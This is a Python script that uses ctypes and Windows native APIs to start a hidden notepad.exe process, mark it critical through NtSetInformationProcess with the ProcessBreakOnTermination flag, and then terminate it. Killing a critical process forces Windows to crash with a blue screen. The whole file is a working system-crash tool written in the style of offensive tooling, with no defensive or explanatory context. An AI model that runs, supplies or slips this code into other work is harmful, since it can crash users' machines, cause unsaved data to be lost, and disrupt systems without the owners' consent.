import ctypes
import ctypes.wintypes
import time
import os
import sys

PROCESS_ALL_ACCESS = 0x1F0FFF
PROCESS_TERMINATE = 0x0001
CREATE_NEW_CONSOLE = 0x00000010
INFINITE = 0xFFFFFFFF

STARTF_USESHOWWINDOW = 0x00000001
SW_HIDE = 0

ProcessBreakOnTermination = 0x1D  # 29


class PROCESS_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("ExitStatus", ctypes.c_ulong),
        ("PebBaseAddress", ctypes.c_void_p),
        ("AffinityMask", ctypes.c_ulong),
        ("BasePriority", ctypes.c_ulong),
        ("UniqueProcessId", ctypes.c_ulong),
        ("InheritedFromUniqueProcessId", ctypes.c_ulong),
    ]


class STARTUPINFOW(ctypes.Structure):
    _fields_ = [
        ("cb", ctypes.wintypes.DWORD),
        ("lpReserved", ctypes.wintypes.LPWSTR),
        ("lpDesktop", ctypes.wintypes.LPWSTR),
        ("lpTitle", ctypes.wintypes.LPWSTR),
        ("dwX", ctypes.wintypes.DWORD),
        ("dwY", ctypes.wintypes.DWORD),
        ("dwXSize", ctypes.wintypes.DWORD),
        ("dwYSize", ctypes.wintypes.DWORD),
        ("dwXCountChars", ctypes.wintypes.DWORD),
        ("dwYCountChars", ctypes.wintypes.DWORD),
        ("dwFillAttribute", ctypes.wintypes.DWORD),
        ("dwFlags", ctypes.wintypes.DWORD),
        ("wShowWindow", ctypes.wintypes.WORD),
        ("cbReserved2", ctypes.wintypes.WORD),
        ("lpReserved2", ctypes.POINTER(ctypes.wintypes.BYTE)),
        ("hStdInput", ctypes.wintypes.HANDLE),
        ("hStdOutput", ctypes.wintypes.HANDLE),
        ("hStdError", ctypes.wintypes.HANDLE),
    ]


class PROCESS_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("hProcess", ctypes.wintypes.HANDLE),
        ("hThread", ctypes.wintypes.HANDLE),
        ("dwProcessId", ctypes.wintypes.DWORD),
        ("dwThreadId", ctypes.wintypes.DWORD),
    ]


kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
ntdll = ctypes.WinDLL("ntdll", use_last_error=True)

kernel32.CreateProcessW.argtypes = [
    ctypes.wintypes.LPCWSTR,
    ctypes.wintypes.LPWSTR,
    ctypes.c_void_p,
    ctypes.c_void_p,
    ctypes.wintypes.BOOL,
    ctypes.wintypes.DWORD,
    ctypes.c_void_p,
    ctypes.wintypes.LPCWSTR,
    ctypes.POINTER(STARTUPINFOW),
    ctypes.POINTER(PROCESS_INFORMATION),
]
kernel32.CreateProcessW.restype = ctypes.wintypes.BOOL

kernel32.TerminateProcess.argtypes = [
    ctypes.wintypes.HANDLE,
    ctypes.wintypes.UINT,
]
kernel32.TerminateProcess.restype = ctypes.wintypes.BOOL

kernel32.CloseHandle.argtypes = [ctypes.wintypes.HANDLE]
kernel32.CloseHandle.restype = ctypes.wintypes.BOOL

ntdll.NtSetInformationProcess.argtypes = [
    ctypes.wintypes.HANDLE,
    ctypes.c_ulong,
    ctypes.c_void_p,
    ctypes.c_ulong,
]
ntdll.NtSetInformationProcess.restype = ctypes.c_long


def create_background_process():
    startup_info = STARTUPINFOW()
    startup_info.cb = ctypes.sizeof(STARTUPINFOW)
    startup_info.dwFlags |= STARTF_USESHOWWINDOW
    startup_info.wShowWindow = SW_HIDE

    process_info = PROCESS_INFORMATION()
    command_line = ctypes.create_unicode_buffer("notepad.exe")

    if not kernel32.CreateProcessW(
        None,
        command_line,
        None,
        None,
        False,
        CREATE_NEW_CONSOLE,
        None,
        None,
        ctypes.byref(startup_info),
        ctypes.byref(process_info),
    ):
        raise ctypes.WinError(ctypes.get_last_error())

    return process_info


def set_process_critical(process_handle, is_critical=True):
    break_on_termination = ctypes.c_ulong(1 if is_critical else 0)

    status = ntdll.NtSetInformationProcess(
        process_handle,
        ProcessBreakOnTermination,
        ctypes.byref(break_on_termination),
        ctypes.sizeof(break_on_termination),
    )

    if status != 0:
        raise ctypes.WinError(ntdll.RtlNtStatusToDosError(status))


def terminate_critical_process(process_handle):
    if not kernel32.TerminateProcess(process_handle, 1):
        raise ctypes.WinError(ctypes.get_last_error())


def main():
    print("[*] Creating background process...")
    process_handle = None
    thread_handle = None
    try:
        proc_info = create_background_process()
        process_handle = proc_info.hProcess
        thread_handle = proc_info.hThread
        process_id = proc_info.dwProcessId
        print(f"[*] Created process with PID: {process_id}")

        print("[*] Setting process as critical...")
        set_process_critical(process_handle, is_critical=True)
        print("[*] Process marked as critical.")

        print("[*] Terminating process...")
        terminate_critical_process(process_handle)

    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        if thread_handle:
            kernel32.CloseHandle(thread_handle)
        if process_handle:
            kernel32.CloseHandle(process_handle)


if __name__ == "__main__":
    main()
